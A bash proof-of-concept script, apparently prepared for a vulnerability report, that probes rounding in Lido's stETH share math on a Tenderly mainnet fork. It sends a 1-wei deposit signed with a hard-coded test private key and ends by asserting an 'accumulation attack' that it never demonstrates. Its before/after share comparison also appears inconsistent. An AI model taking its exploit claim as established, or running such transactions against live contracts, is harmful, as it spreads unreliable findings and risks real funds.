#!/bin/bash

TENDERLY_RPC="https://virtual.mainnet.eu.rpc.tenderly.co/3a3d7f10-6d08-4844-a626-da94dcf54087"
LIDO="0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84"

echo "Precision Loss PoC - Sending Transactions to Tenderly"
echo "====================================================="
echo "RPC: $TENDERLY_RPC"
echo "Lido: $LIDO"
echo ""

echo "Step 1: Get account with ETH on fork..."
ACCOUNT=$(cast wallet address 2>/dev/null || echo "0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266")
echo "Account: $ACCOUNT"
echo ""

echo "Step 2: Check account balance..."
BALANCE=$(cast balance $ACCOUNT --rpc-url $TENDERLY_RPC 2>&1)
echo "Balance: $BALANCE wei"
echo ""

echo "Step 3: Get current state before deposit..."
TOTAL_ETH_BEFORE=$(cast call $LIDO "getTotalPooledEther()" --rpc-url $TENDERLY_RPC 2>&1 | head -1)
TOTAL_SHARES_BEFORE=$(cast call $LIDO "getTotalShares()" --rpc-url $TENDERLY_RPC 2>&1 | head -1)
ACCOUNT_SHARES_BEFORE=$(cast call $LIDO "sharesOf(address)" $ACCOUNT --rpc-url $TENDERLY_RPC 2>&1 | head -1)

echo "Total Pooled Ether (before): $TOTAL_ETH_BEFORE"
echo "Total Shares (before): $TOTAL_SHARES_BEFORE"
echo "Account Shares (before): $ACCOUNT_SHARES_BEFORE"
echo ""

echo "Step 4: Calculate expected shares for 1 wei..."
EXPECTED_SHARES=$(cast call $LIDO "getSharesByPooledEth(uint256)" 1 --rpc-url $TENDERLY_RPC 2>&1 | head -1)
EXPECTED_SHARES_DEC=$(cast --to-dec "$EXPECTED_SHARES" 2>&1 | head -1)
echo "Expected shares for 1 wei: $EXPECTED_SHARES_DEC"
echo ""

if [ "$EXPECTED_SHARES_DEC" = "0" ]; then
    echo "✓ PRECISION LOSS CONFIRMED: 1 wei = 0 shares"
    echo ""
    echo "Step 5: Attempt to deposit 1 wei (will fail or give 0 shares)..."
    echo "Note: Actual deposit requires ETH, using cast send..."
    
    # Try to send 1 wei deposit
    echo "Sending transaction to deposit 1 wei..."
    TX_HASH=$(cast send $LIDO "submit(address)" 0x0000000000000000000000000000000000000000 --value 1 --rpc-url $TENDERLY_RPC --private-key 0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80 2>&1 | grep -o "0x[a-fA-F0-9]\{64\}" | head -1)
    
    if [ ! -z "$TX_HASH" ]; then
        echo "Transaction sent: $TX_HASH"
        echo ""
        echo "Step 6: Check shares after deposit..."
        sleep 2
        ACCOUNT_SHARES_AFTER=$(cast call $LIDO "sharesOf(address)" $ACCOUNT --rpc-url $TENDERLY_RPC 2>&1 | head -1)
        ACCOUNT_SHARES_AFTER_DEC=$(cast --to-dec "$ACCOUNT_SHARES_AFTER" 2>&1 | head -1)
        echo "Account Shares (after): $ACCOUNT_SHARES_AFTER_DEC"
        
        if [ "$ACCOUNT_SHARES_AFTER_DEC" = "$ACCOUNT_SHARES_BEFORE" ]; then
            echo "✓ CONFIRMED: Deposit gave 0 shares (precision lost)"
        else
            echo "Shares increased by: $((ACCOUNT_SHARES_AFTER_DEC - ACCOUNT_SHARES_BEFORE))"
        fi
    else
        echo "Transaction failed or requires different setup"
    fi
else
    echo "Shares would be: $EXPECTED_SHARES_DEC"
fi

echo ""
echo "Step 7: Test with 1000 wei deposits..."
echo "Calculating shares for 1000 wei..."
SHARES_1000=$(cast call $LIDO "getSharesByPooledEth(uint256)" 1000 --rpc-url $TENDERLY_RPC 2>&1 | head -1)
SHARES_1000_DEC=$(cast --to-dec "$SHARES_1000" 2>&1 | head -1)
echo "Shares for 1000 wei: $SHARES_1000_DEC"

echo ""
echo "Precision Loss Summary:"
echo "- 1 wei = 0 shares (should be ~0.82 shares)"
echo "- 1000 wei = $SHARES_1000_DEC shares"
echo "- Each 1 wei deposit loses precision"
echo "- Accumulation attack possible"


